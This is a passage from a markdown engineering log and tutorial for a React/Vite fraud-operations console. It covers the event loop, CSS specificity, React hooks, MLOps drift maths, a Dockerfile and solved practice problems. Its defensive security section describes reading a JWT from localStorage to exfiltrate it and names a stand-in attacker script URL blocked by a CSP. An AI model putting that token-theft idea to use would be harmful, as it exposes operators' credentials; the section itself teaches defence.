| **F11** | Why bind Vite explicitly to `127.0.0.1` instead of `localhost` on Windows? | Eliminates IPv6 (`::1`) vs IPv4 loopback fallback connection latency/refusals during PowerShell & automated browser probes. |
| **F12** | How does V8's Nursery Scavenger handle React render allocations? | Reclaims ~90% of short-lived JSX blueprint objects in `~1 ms` semi-space flips without forcing major Old-Space pauses. |
| **F13** | How will Day 59 prevent `useEffect` WebSocket leaks on rapid tab switching? | Returning cleanup `() => ws.close()`, verified locally on every dev boot by Day 57's `<StrictMode>` double mount! |
| **F14** | Why use `HTML5 <canvas>` (`Apache ECharts`) over `<svg>` on Day 60? | Avoids creating/mutating thousands of heavy SVG DOM nodes during high-TPS throughput & P99 telemetry streaming. |
| **F15** | How does `VirtualDomProbe` prevent `score=89` / `band='CLEARED'` drift? | Derives `bandForScore(probe.simulatedRiskScore)` purely during render instead of storing duplicate synchronized `useState`. |
| **F16** | Why keep financial amounts as `amount_cents: int` in React & Go? | Eliminates IEEE-754 floating-point penny rounding errors (`19.99 + 0.01 = 19.999999999999996`). |
| **F17** | How do Day 58's TailwindCSS utilities link cleanly into Day 57's CSS? | Day 57's `--nv-*` semantic CSS Custom Properties in `tokens.css` map directly into Tailwind `@theme` & Shadcn CSS variables. |
| **F18** | Contrast `useState` Client State vs `TanStack Query` Server State (`Day 64`). | `useState` owns local browser toggles (`density`, `activeView`); `TanStack Query` caches, dedupes, retries & invalidates remote backend state. |
| **F19** | Why does fraud ML suffer without Day 61's Analyst Triage UI? | Chargebacks take `30–90` days (`label delay`), blinding retraining DAGs; analyst verdicts supply same-day verified ground truth! |
| **F20** | What distinguishes Covariate Drift from Concept Drift (`Day 68`)? | Covariate drift shifts input distribution $P(X)$ (`holiday spend`); Concept drift changes fraud meaning $P(Y \mid X)$ (`new fraud tactic`). |
| **F21** | What does `PSI >= 0.25` mean in Evidently AI (`Day 68`)? | Severe feature distribution divergence requiring automated Airflow retraining (`Day 66`) + human investigation. |
| **F22** | Why must an Airflow pipeline ALWAYS be a DAG (no cycles)? | Acyclicity guarantees topological sort order & finite pipeline execution without infinite circular deadlocks. |
| **F23** | What prevents corrupted candidate models from reaching production (`Days 67 & 69`)? | MLflow Champion-vs-Challenger gates enforce `PR-AUC`, `<= 1e-5` ONNX parity & `< 12ms` latency before stage promotion! |
| **F24** | Why NEVER store raw card PANs or CVVs inside React state or `localStorage`? | Enforces PCI-DSS scope minimization (`only masked/UUID identifiers enter the browser DOM or logs`). |
| **F25** | Exact 4-stage proof printed by `.\scripts\frontend\verify_day57_react.ps1`? | **`DAY_57_REACT_VITE_SHELL_VERIFIED`** (`tsc 0 errors` + `Vitest 5/5` + `Vite build` + live HTTP `200` on `/`, `/@vite/client`, `/src/main.tsx`, `/src/App.tsx`). |

---

## 58. Final Comprehensive Day 57 Sign-Off & Weeks 9–10 Execution Readiness Matrix

```text
================================================================================
   NOVARIS — DAY 57 MASTER VERIFICATION & CURRICULUM COMPLETION CERTIFICATE
================================================================================
   Deliverable Track   : Phase 5 (Frontend + MLOps) — Week 9, Day 57
   Objective           : Stand up React 19 + TypeScript + Vite Operations Shell
   Files Delivered     : package.json, lockfile, 3x tsconfig, vite.config.ts,
                         index.html, vite-env.d.ts, types/shell.ts, config/,
                         tokens.css, shell.css, 4x Components, App.tsx, main.tsx,
                         tests/{setup.ts, App.test.tsx}, 2x verify scripts,
                         7x styled frontend/ & scripts/ READMEs, + Action Log
   Verification Proof  : tsc -b --noEmit        -> 0 errors (strict TS 7.1.2)
                         vitest run           -> 5 / 5 PASSED (176ms)
                         vite build           -> 22 modules in 195ms
                         Live HTTP ESM Probe  -> GET /, client, main, App = 200 OK
   Documentation Depth : Complete Zero-to-Principal Day 57 + All Phase 5 Stacks
                         (React, TS, Vite, Vitest, Tailwind, Shadcn, WS, ECharts,
                          TanStack Query, Airflow, MLflow, Evidently + FinTech)
   Status Seal         : DAY_57_REACT_VITE_SHELL_VERIFIED (Ready for Day 58!)
================================================================================
```

---

## 59. Browser Event Loop Physics: Microtasks, Macrotasks, `requestAnimationFrame` & UI Frame Ordering

To understand *why* poorly written JavaScript freezes Chrome tabs—and why React 19's `createRoot` batches updates cleanly—you must see how a single browser tab schedules asynchronous work cleanly on **one single UI main thread**:

```text
┌─────────────────────────────────────────────────────────────────────────┐
│                    ONE CHROME RENDERER MAIN THREAD                      │
├─────────────────────────────────────────────────────────────────────────┤
│  1. Run 1 MACROTASK from Task Queue                                     │
│     (e.g., Click handler, setTimeout, WebSocket `onmessage` callback)   │
│         │                                                               │
│         ▼                                                               │
│  2. Drain ENTIRE MICROTASK QUEUE (`while (!microtasks.empty())`)        │
│     (Promise `.then()`, `async/await` continuations, `queueMicrotask`)  │
│     WARNING: Infinite `queueMicrotask` loop starves Step 3 forever!     │
│         │                                                               │
│         ▼                                                               │
│  3. Render Opportunity (~every 16.67ms @ 60Hz / 8.33ms @ 120Hz):        │
│     a) `requestAnimationFrame()` callbacks (ideal for Day 60 charts!)   │
│     b) CSS Style Recalculation -> Layout -> Paint -> GPU Composite      │
└─────────────────────────────────────────────────────────────────────────┘
```

### Concrete Multi-Queue Trace Inside Chrome
Suppose on **Day 59** a WebSocket payment arrives (`Macrotask`) containing `setLastEvent(...)`, accompanied by a resolved `Promise.resolve().then(...)` (`Microtask`) and a `setTimeout(..., 0)` (`next Macrotask`):
1. `WebSocket.onmessage` executes (`React 19 batches setLastEvent + setCount cleanly into 1 render!`).
2. Before Chrome repaints pixels, the **entire Microtask Queue** (`Promise.then`) drains!
3. Chrome hits the **Render Phase** (`requestAnimationFrame` + React Commit + GPU Composite).
4. **Only in the next loop tick** does `setTimeout(..., 0)` execute!

---

## 60. CSS Engine Internals: Specificity Vectors `(a,b,c)`, `--nv-*` Runtime Resolution & GPU Compositing Layers

### 60.1 Why CSS Bugs Happen (Understanding Exact `(a, b, c)` Specificity Math)
When two CSS rules target the exact same HTML `<button>`, Chrome breaks ties deterministically by comparing 3-element lexicographical tuples **$(a, b, c)$** (`never base-10 arithmetic!`):
- $a$: Number of `#id` selectors (`#hero` -> `(1, 0, 0)`)
- $b$: Number of `.class`, `[attribute]`, and `:pseudo-class` selectors (`.nv-tab-btn[aria-selected='true']` -> `(0, 2, 0)`)
- $c$: Number of element tag & `::pseudo-element` selectors (`button::before` -> `(0, 0, 2)`)

Look closely at [`shell.css`](../../../frontend/src/styles/shell.css):
- `.nv-tab-btn` has specificity `(0, 1, 0)`.
- `.nv-tab-btn[aria-selected='true']` has specificity `(0, 2, 0)` -> cleanly overrides default transparent button styling whenever ARIA state switches `false -> true`!
- **Why NOVARIS avoids `#id` CSS selectors AND `!important`:** Keeping every rule flat in `(0, 1, 0)..(0, 2, 0)` makes **Day 58 TailwindCSS utilities** override or layer seamlessly with zero CSS specificity wars!

### 60.2 Why `--nv-*` Custom Properties Outperform Static Sass Variables (`$var`)
Old Sass `$bg: #050914` variables disappear completely at build time (`static`). Modern W3C CSS Custom Properties (`--nv-bg-canvas: #050914`) live **live inside the browser CSSOM at runtime**—meaning toggling one attribute on the root (`data-theme="high-contrast"` on Day 58!) dynamically re-skins all 40 nested cards simultaneously in `< 0.3 ms` with zero JS re-renders!

### 60.3 CPU Layout Triggers vs GPU Composited-Only Properties

| CSS Property Changed | Browser Pipeline Work Triggered | Frame Cost at `3,500 TPS` UI Updates | NOVARIS Usage |
| :--- | :--- | :--- | :--- |
| **`width`, `height`, `top`, `margin`** | Layout (Reflow) + Paint + Composite | High (forces sibling geometry recalculation!) | Reserved strictly for static responsive grid shells |
| **`background-color`, `box-shadow`** | Skip Layout -> Paint + Composite | Medium | Static surfaces & hover highlights |
| **`transform: translateY(-2px)`, `opacity`** | **Composite-Only on GPU!** (Skips Layout & Paint!) | **Zero CPU geometry cost (`< 0.1ms`!)** | Used cleanly in `.nv-slot-card:hover` & `.nv-action-btn:hover`! |

---

## 61. FinTech Browser Security Architecture: JWT Threat Models, CSRF vs CORS & Content Security Policy (`CSP`)

Building a real-time banking operations console opens security risks that pure backend ML engineers rarely encounter:

1. **Where Should Analyst JWTs Live (`localStorage` XSS vs `HttpOnly; Secure; SameSite=Strict` Cookie)?**
   - **`localStorage` Threat:** Any JavaScript (including an injected compromised npm sub-dependency!) can execute `localStorage.getItem('jwt')` and silently exfiltrate operator credentials!
   - **Preferred Production Banking Design:** Short-lived access tokens kept strictly in memory OR **`HttpOnly; Secure; SameSite=Strict`** cookies readable ONLY by the HTTP TLS transport layer (`invisible` to JavaScript `document.cookie`!), paired cleanly with Day 57's **same-origin reverse proxy (`/api/gateway/*`)**!
2. **Same-Site Protection & Content Security Policy (`CSP`):**
   - `Content-Security-Policy: default-src 'self'; connect-src 'self' wss:; script-src 'self'; object-src 'none';` guarantees that even if an unexpected injection slipped past HTML escaping, the browser kernel refuses loading untrusted remote scripts (`evil.example/steal.js`) or connecting WebSockets to unauthorized external hosts!
   - Note how our Day 57 [`index.html`](../../../frontend/index.html) inline SVG favicon uses a safe static `image/svg+xml` `<link>` (`data:image/svg+xml`) and zero third-party `<script>` CDN tags—making strict `script-src 'self'` CSP compliance trivial in Phase 6!

---

## 62. React 19 Complete Hooks & Concurrent Primitives Compendium (`useState` to `useOptimistic` With NOVARIS Examples)

| Hook | What Problem It Solves | Phase 5 Day | Concrete NOVARIS Usage Pattern |
| :--- | :--- | :---: | :--- |
| **`useState`** | Component-local reactive UI memory (`UI = f(state)`) | **Day 57 ✅** | Active shell tab (`activeView`), compact/comfortable `density`, `VirtualDomProbe` cycle counter |
| **`useEffect`** | Synchronizing React cleanly with external imperative systems (sockets/timers/DOM titles) | **Day 59** | Opening `/ws` WebSocket connection + returning mandatory `() => ws.close()` cleanup |
| **`useRef`** | Mutable box across renders that does **NOT** trigger re-renders when `.current` mutates | **Day 60** | Holding Apache ECharts `echarts.init(canvasRef.current)` instance handle cleanly |
| **`useMemo` / `useCallback`** | Caching expensive pure computations or keeping callback identities stable across children | **Days 60–61** | Memoizing sorted top-`10` `abs(shap_log_odds)` factor arrays across large triage lists |
| **`useTransition`** | Marking heavy non-urgent UI updates interruptible so typing/clicking stays `60 FPS` | **Day 61** | Filtering `500` flagged transactions by `account_id` while typing smoothly in search box |
| **`useOptimistic` (React 19)** | Immediately showing expected mutation outcome before HTTP `POST` settles (`rollback` on fail!) | **Day 64** | Clicking `Confirm Fraud` dims/badges case instantaneously while Go Gateway persists to PostgreSQL! |

---

## 63. TypeScript 7 Generics, `keyof`, `ReturnType` & Template Literal Event Contracts From Scratch

Beyond simple interfaces (`interface ShellEnvironmentConfig`), **TypeScript Generics** act like **functions over types**—eliminating duplicated boilerplate cleanly across API clients (`Days 59–64`):

```typescript
// 1. Generic Envelope Wrapper matching Go Gateway JSON telemetry envelopes cleanly:
export interface ApiResponse<TData> {
  readonly requestId: string;
  readonly processTimeMs: number;
  readonly payload: TData;
}

// Reused across ANY endpoint with 100% static payload autocomplete:
type ScoreEnvelope = ApiResponse<{ readonly risk_score: number; readonly decision: 'CLEARED' | 'REVIEW' | 'DECLINED' }>;

// 2. `keyof` + Indexed Access Types (`guarantees property paths can never typo!`):
export function pickField<TObj, TKey extends keyof TObj>(obj: TObj, key: TKey): TObj[TKey] {
  return obj[key];
}

// 3. Template Literal Unions for Day 59 Kafka-to-WebSocket Topic Strings:
type KafkaTopic = `novaris.tx.${'enriched' | 'fraud_cleared' | 'fraud_reviews' | 'declined' | 'dlq'}`;
// Passing "novaris.tx.typod" fails TypeScript compile immediately!
```

---

## 64. Inside `Vitest 5` + `JSDOM 31` + `Testing Library 16`: Module Graph Transforms, `vi.useFakeTimers` & Event Dispatch

Why did `vitest run` execute all `5` React 19 UI specs in **`176 ms`** inside Node.js without starting Chrome?
1. **Shared Vite Graph Engine:** Vitest loads [`vite.config.ts`](../../../frontend/vite.config.ts) directly, inheriting `@/` aliases, TSX compilation (`@vitejs/plugin-react`), and CSS handling (`tokens.css`, `shell.css`)—zero separate Babel or Jest transform drift!
2. **JSDOM Environment:** Before running `tests/App.test.tsx`, Vitest instantiates a synthetic browser DOM (`globalThis.window`, `globalThis.document`, CSSOM) inside Node.
3. **Accessible Queries (`Testing Library`):**
   - Priority 1 (`Best`): `getByRole('tab', { name: 'Virtual DOM Probe' })` — verifies BOTH visible behavior AND screen-reader accessibility simultaneously!
   - Priority 2 (`Semantic Contract`): `getByTestId('novaris-shell-header')` — captures exact live element reference `headerBefore` to assert `expect(headerAfter).toBe(headerBefore)` (proving Fiber preserved the header node without remounting!).
4. **Deterministic Teardown (`tests/setup.ts`):** `afterEach(() => cleanup())` unmounts React trees cleanly between every `it(...)` block so no test leaks listeners or DOM state into its neighbor.

---

## 65. Line-by-Line Teaching Commentary Across Core Day 57 Statements (`vite.config.ts`, `main.tsx`, `tokens.css`, `ShellHeader.tsx`)

To ensure **zero mystery remains** on any single line of Day 57 source code, trace these `8` high-density architectural idioms directly from our repo files:

1. **`fileURLToPath(new URL('./src', import.meta.url))` ([`vite.config.ts`](../../../frontend/vite.config.ts#L42)):**  
   In ES Modules, legacy CommonJS `__dirname` does not exist. `import.meta.url` provides the `file:///C:/.../frontend/vite.config.ts` URI, and `new URL('./src', ...)` + `fileURLToPath(...)` resolves OS-native paths identically on Windows (`C:\...`) and Linux (`/home/...`).
2. **`rewrite: (path) => path.replace(/^\/api\/gateway/, '')` ([`vite.config.ts`](../../../frontend/vite.config.ts#L56)):**  
   Go Gateway mounts `/healthz` and `/v1/payments` at root `/` (not `/api/gateway/...`). Stripping `/api/gateway` transparently inside Vite proxy bridges browser same-origin routes to Go's exact Phase 1–4 endpoints untouched!
3. **`if (!rootContainer) { throw new Error(...) }` ([`main.tsx`](../../../frontend/src/main.tsx#L24-L26)):**  
   Satisfies TypeScript `strictNullChecks` (`HTMLElement | null -> HTMLElement`) AND gives operators an immediate human-readable diagnostic if an HTML template deploy breaks `#root`.
4. **`import '@/styles/tokens.css'; import '@/styles/shell.css';` ([`main.tsx`](../../../frontend/src/main.tsx#L19-L20)):**  
   Strict import ordering guarantees CSS Custom Properties (`:root { --nv-* }`) exist in CSSOM *before* component layout selectors (`background: var(--nv-bg-glass)`) reference them.
5. **`-webkit-font-smoothing: antialiased; box-sizing: border-box;` ([`tokens.css`](../../../frontend/src/styles/tokens.css#L50-L65)):**  
   Setting `border-box` universally prevents `padding` from blowing out 3-column grid track widths (`1fr + padding + border` overflows horizontally without `border-box`!).
6. **`overflow-x: clip;` ([`shell.css`](../../../frontend/src/styles/shell.css#L16)):**  
   Unlike legacy `overflow-x: hidden`, `clip` trims glowing radial gradient edges cleanly WITHOUT breaking `position: sticky` on `<header className="nv-header">`! (A classic CSS trap!)
7. **`aria-selected={activeView === tab.id}` ([`ShellHeader.tsx`](../../../frontend/src/components/ShellHeader.tsx#L87)):**  
   Drives BOTH screen-reader announcement AND CSS visual active highlight pill (`[aria-selected='true']`) from one boolean expression (`zero` manual `active` class toggling!).
8. **`Object.isFrozen(config)` ([`App.test.tsx`](../../../frontend/tests/App.test.tsx#L73)):**  
   Enforces at test runtime that Vite config wrappers remain sealed against accidental mutation anywhere in browser memory.

---

## 66. Extended Phase 5 MLOps Mathematics: Jensen-Shannon Drift, Brier Murphy Decomposition & PR-AUC Threshold Proof

To unify **Week 9's React Telemetry UI** seamlessly with **Week 10's Retraining & Drift Loop**, look carefully at three core statistical pillars governing Phase 5's ML evaluation screens:

### 66.1 Symmetrized Jensen-Shannon Divergence (`JSD`) Over Unbounded Kullback-Leibler (`KL`)
Why do MLOps drift engines prefer bounded **Jensen-Shannon Divergence (`JSD`)** when zero-probability bins appear in nightly creditcard traffic?
- Raw KL divergence $\text{KL}(P \| Q) = \sum_i P_i \ln(P_i / Q_i)$ shoots to $+\infty$ whenever one live quantile bin has $Q_i = 0$ while $P_i > 0$, AND is asymmetric ($\text{KL}(P \| Q) \ne \text{KL}(Q \| P)$).
- Defining midpoint mixture $M = \frac{1}{2}(P + Q)$ makes **JSD** symmetric, finite everywhere, and bounded cleanly inside $[0, 1]$ bits (using $\log_2$):
  $$\text{JSD}(P \| Q) = \frac{1}{2}\,\text{KL}(P \| M) + \frac{1}{2}\,\text{KL}(Q \| M) \in [0, 1]$$
  And $\sqrt{\text{JSD}}$ forms a **true metric space** (satisfies triangle inequality!) so drift distance between Week 7 training data, Week 9 Black Friday bursts, and Week 10 post-retraining data plots cleanly on Apache ECharts!

### 66.2 Murphy (1973) Decomposition of Brier Calibration Error (`MLflow Registry Quality Gate`)
When **Day 67 MLflow** evaluates a nightly candidate trained from fresh analyst `fraud_reviews` labels, a calibrated probability score `0.70` MUST mean `~70%` empirical fraud frequency—otherwise NOVARIS's `0-30 / 30-70 / 70-100` Chow thresholds shift silently! **Murphy's Theorem** decomposes Brier Score cleanly across $K$ probability bins:
$$\text{BS} = \frac{1}{N}\sum_{i=1}^{N}(\hat{p}_i - y_i)^2 = \underbrace{\frac{1}{N}\sum_{k=1}^{K} n_k(\hat{p}_k - \bar{y}_k)^2}_{\text{Reliability (Calibration Error} \downarrow \text{)}} - \underbrace{\frac{1}{N}\sum_{k=1}^{K} n_k(\bar{y}_k - \bar{y})^2}_{\text{Resolution (Discrimination} \uparrow \text{)}} + \underbrace{\bar{y}(1 - \bar{y})}_{\text{Uncertainty (Base Rate)}}$$
- **Reliability $\to 0$** proves scores match true empirical probabilities.
- **Resolution $\uparrow$** proves the retrained XGBoost separates fraud from safe payments sharply around the `0.172%` extreme base rate!

### 66.3 Why Precision-Recall AUC (`PR-AUC`) Beats Accuracy & ROC-AUC in `fraud_reviews` Retraining
Under NOVARIS's `0.1727%` fraud rate (`~1.7` frauds per `1,000` checkouts):
- A trivial model predicting `"CLEARED"` `100%` of the time achieves **`99.83%` Accuracy** (`catastrophic 0% fraud caught!`),
- **ROC-AUC** pairs True Positive Rate against False Positive Rate ($\frac{\text{FP}}{\text{TN} + \text{FP}}$), where giant $\text{TN} \approx 84,970$ dilutes `1,000` false declines down to `1.1% FPR`, hiding alert-queue exhaustion from Day 61 analysts!
- **Precision-Recall AUC (`PR-AUC`):** Uses $\text{Precision} = \frac{\text{TP}}{\text{TP} + \text{FP}}$ directly comparing true frauds against analyst workload (`TP + FP` queued!). When Week 10 MLflow plots `v_{k+1}` vs `v_k`, `PR-AUC` aligns 1-to-1 with real fraud analyst fatigue!

---

## 67. Phase 6 Production Containerization Preview: Multi-Stage Vite -> Unprivileged Nginx Ingress Routing

Once Week 9 builds NOVARIS's UI (`vite build -> dist/`), **production deployment NEVER runs `vite dev`** (`unminified TSX`). Instead, Kubernetes builds a tiny **two-stage Docker image (`< 25 MB`!)**:

```dockerfile
# Stage 1: Build Static Chunks Using Exact Locked Dependencies (`Node 24`)
FROM node:24-alpine AS builder
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
RUN npm run typecheck && npm run build

# Stage 2: Serve Immutable Static Assets + Reverse-Proxy APIs (`Unprivileged Nginx`)
FROM nginxinc/nginx-unprivileged:alpine AS runtime
COPY --from=builder /app/dist /usr/share/nginx/html
EXPOSE 8080
```

Look closely at the **production cache header split**:
- `location /assets/` -> `Cache-Control: public, max-age=31536000, immutable` (`react-vendor-BiUY56GW.js` caches 1 year!).
- `location = /index.html` -> `Cache-Control: no-cache, must-revalidate` (guarantees browsers always pick up fresh chunk digests right after rolling deploys!).
- `location /api/gateway/` & `/api/fraud/` & `/ws` -> forwarded inside cluster to Go (`:8080`) & Python (`:8090`), matching Day 57's `vite.config.ts` proxy paths 100%!

---

## 68. Extended Worked Quantitative & Architectural Practice Problems (`Problems 11–25` Solved End-to-End)

11. **Problem 11 — Vite Native ESM Round-Trips vs Pre-Bundling:** If `react` exports `140` internal subfiles and Vite skipped dependency pre-bundling, how many HTTP requests would Chrome make on refresh vs pre-bundled `1` chunk?  
    *Solution:* `140` HTTP fetches vs **`1` pre-bundled HTTP fetch (`node_modules/.vite/deps/react.js`)** — cutting dev network waterfalls by **`99.3%`**!
12. **Problem 12 — TypeScript Cardinality Reduction:** Suppose a payment triage dialog stores `status: string` vs `status: 'PENDING' | 'CONFIRMED_FRAUD' | 'FALSE_POSITIVE'`. Compare reachable bugs.  
    *Solution:* `|string| = ∞` (unbounded typos like `"fraud"` crash switch statements), vs strictly **$3$ valid states** proven exhaustive by `tsc --noEmit`!
13. **Problem 13 — Frame Budget Timing Split:** At `120 Hz` (`8.33 ms` total frame), if React Fiber diff takes `0.18 ms`, CSS style/layout takes `0.92 ms`, and Apache ECharts canvas draw takes `2.40 ms`, what percentage of frame headroom remains?  
    *Solution:* Total work $= 0.18 + 0.92 + 2.40 = 3.50\text{ ms}$; remaining safety margin $= (8.33 - 3.50)/8.33 = \mathbf{58.0\%}$ headroom!
14. **Problem 14 — CSS Lexicographical Specificity Tie-Breaker:** Compare `(0, 1, 2)` vs `(0, 2, 0)` vs `(1, 0, 0)`. Which wins?  
    *Solution:* `(1, 0, 0)` (`#id`) beats `(0, 2, 0)` (`.nv-tab-btn[aria-selected='true']`) which beats `(0, 1, 2)` — tuple comparison stops at the leftmost higher component!
15. **Problem 15 — Ring Buffer Heap Allocation Safety:** If each live WebSocket transaction alert is `~1.2 kB` and Day 60 runs a `W = 250` bounded queue instead of unbounded storage over `8 hours` (`50 tx/s`), compare browser heap consumption.  
    *Solution:* Bounded ring buffer $= 250 \times 1.2\text{ kB} = \mathbf{300\text{ kB}}$ constant forever vs Unbounded $= 50 \times 28,800 \times 1.2\text{ kB} = \mathbf{1.728\text{ GB}}$ (guaranteed Chrome tab crash!).
16. **Problem 16 — `HTTP` Polling vs WebSocket Overhead at `100` Open Analyst Tabs:** Each poll carries `~600 B` HTTP headers every `250 ms`. How much pure wasted header bandwidth disappears when switching to Day 59 WebSockets pushing `10` actual flagged tx/sec?  
    *Solution:* Polling bandwidth $= 100 \times 4 \times 600\text{ B} = 240\text{ kB/s}$ even with ZERO fraud! WebSocket pushes strictly `10 * 14B` header framing $= 140\text{ B/s}$ (**`99.94%` overhead reduction**!).
17. **Problem 17 — Chow Reject Band Decision Verification:** Compute `bandForScore(x)` across boundary scores `{0, 29, 30, 69, 70, 100}`.  
    *Solution:* `0 -> CLEARED`, `29 -> CLEARED`, `30 -> REVIEW`, `69 -> REVIEW`, `70 -> DECLINED`, `100 -> DECLINED` — exact half-open `[0,30) / [30,70) / [70,100]` partitioning!
18. **Problem 18 — Pure Component `<StrictMode>` Probe:** What happens in `dev` if a naive developer puts `totalRendersGlobal += 1` inside `App()` body instead of `useState`?  
    *Solution:* React 19 `<StrictMode>` double-invokes renders and exposes corrupted `2x` side-effect mutations immediately locally!
19. **Problem 19 — PSI Quantile Drift Calculation:** Given `1` bin jumping from $p^{\text{ref}} = 0.10$ to $p^{\text{live}} = 0.40$, compute its single-bin PSI contribution.  
    *Solution:* $(0.40 - 0.10)\ln(0.40 / 0.10) = 0.30 \times \ln(4) = 0.30 \times 1.3863 = \mathbf{+0.4159}$ (`>= 0.25` severe drift alarm by itself!).
20. **Problem 20 — JSD Finite Bound Verification:** If $P_1 = 1, Q_1 = 0$, compute `KL(P || Q)` vs `JSD(P || Q)`.  
    *Solution:* `KL` $= 1 \cdot \ln(1/0) = +\infty$, whereas $M_1 = 0.5 \implies \text{JSD} = \frac{1}{2}(1\log_2 2 + 0) = \mathbf{0.50\text{ bits}}$ (always bounded in $[0,1]$!).
21. **Problem 21 — Floating Point Penny Corruption:** Compute `(0.1 + 0.2) === 0.3` in IEEE-754 float64 (`JavaScript number`) vs integer cents `10 + 20 === 30`.  
    *Solution:* `0.1 + 0.2 = 0.30000000000000004 !== 0.3` (`false`!), whereas integer `10 + 20 === 30` (`true` always!).
22. **Problem 22 — Vitest Reference Identity Assertion:** Why does `expect(screen.getByTestId('novaris-shell-header')).toBe(headerBefore)` beat `toBeInTheDocument()` for proving selective reconciliation?  
    *Solution:* `toBeInTheDocument()` passes even if `<header>` was destroyed and freshly re-inserted into the DOM! `.toBe(headerBefore)` uses JavaScript `Object.is` strict pointer identity, proving the exact DOM object in V8/JSDOM memory stayed mounted!
23. **Problem 23 — Airflow DAG Acyclicity Guard:** Suppose Task A (`retrain`) declares dependency `monitor_drift >> retrain >> deploy >> monitor_drift`. Valid?  
    *Solution:* **Invalid!** Introduces a directed cycle; Airflow immediately raises `AirflowDagCycleException`. Instead, drift runs on schedule or sensor edge (`monitor_drift` -> trigger **next** `DAGRun`), keeping each graph strictly acyclic!
24. **Problem 24 — Nginx Immutable Cache Header Hazard:** What happens if someone applies `Cache-Control: max-age=31536000, immutable` accidentally to `index.html` instead of `/assets/`?  
    *Solution:* Returning operators stay stuck on old `index.html` pointing to deleted chunk hashes (`404 ChunkLoadError`) for up to 1 year! Always set `no-cache` on `index.html` and 1-year `immutable` strictly on content-hashed `/assets/*`!
25. **Problem 25 — Day 57 Zero-Mock Audit Verification:** Does any file under `frontend/src/` contain fake balances (`$14,892,100`), fake transaction UUIDs, or fake merchant streams?  
    *Solution:* **Zero (`0`)** — confirmed statically across `frontend/src/` and asserted directly via `"Zero Mock Data"` rendering tests in [`App.test.tsx`](../../../frontend/tests/App.test.tsx).

---

## 69. Pre-Day 58 Readiness Scorecard & Extended Study Map (`Days 57 -> 70`)

| Readiness Dimension | Day 57 Verified State | Next Touchpoint (`Day 58+`) | Status |
| :--- | :--- | :--- | :---: |
| **React 19 Runtime + StrictMode** | `react@19.3.1`, `createRoot` + `<StrictMode>` verified | Day 58 adds responsive Shadcn sidebar & routes | ✅ Ready |
| **Strict TypeScript 7 Compiler** | `tsc -b --noEmit` `0` errors (`TS5102` resolved cleanly) | Day 58 adds Shadcn/Radix component prop types | ✅ Ready |
| **Vite 8 Native ESM & Proxies** | `396ms` dev server, `195ms` build, `/api/*` + `/ws` proxies | Day 59 attaches live WS client directly to `/ws` | ✅ Ready |
| **Design Tokens & Accessibility** | `--nv-*` variables, ARIA tabs, `prefers-reduced-motion` | Day 58 maps `--nv-*` into TailwindCSS theme cleanly | ✅ Ready |
| **Vitest 5 + Testing Library** | `5/5` JSDOM specs (`176ms`), DOM identity proof | Expand alongside every Days 58–64 component! | ✅ Ready |

---

## 70. Master Zero-to-Principal Day 57 Encyclopedia Completion Seal

```text
================================================================================
   NOVARIS — DAY 57 MASTER ENCYCLOPEDIA & COMPLETION CERTIFICATE (SECTION 70)
================================================================================
   Document Scope     : End-to-End Day 57 Engineering Log + Complete Phase 5
                        Stack Reference (Days 57–70 Beginner -> Principal)
   Topics Covered     : React 19 Fiber & VDOM Math | TypeScript 7 Type Algebra
                        Vite 8 Native ESM DAG & Cache Physics | Vitest + JSDOM
                        CSS Specificity & GPU Compositing | V8 GC & Event Loop
                        Browser Security & PCI-DSS | WebSockets | ECharts Canvas
                        TreeSHAP Waterfall UI | TanStack Query | Airflow DAGs
                        MLflow Registry | Evidently AI (PSI / KS / JSD / W1)
   Live Verification  : DAY_57_REACT_VITE_SHELL_VERIFIED (`0` TS errs, `5/5`
                        Vitest, `195ms` Vite build, HTTP 200 on `:15173`)
   Next Milestone     : Day 58 — UI Foundation (`TailwindCSS + Shadcn UI`)
================================================================================
```

---

<div align="center">

<!-- Bottom Banner -->
<p align="center">
  <img src="../../../assets/footer.svg" alt="NOVARIS Footer" width="100%" />
</p>

<p align="center">
  <strong>NOVARIS Engineering Action Log • Day 57 (Complete React 19 + TS 7 + Vite 8 + Full Phase 5 Tech & ML Theory Encyclopedia) • Maintained by <a href="https://github.com/charan21042005">Tokachichu Sri Charan</a></strong>
</p>

</div>
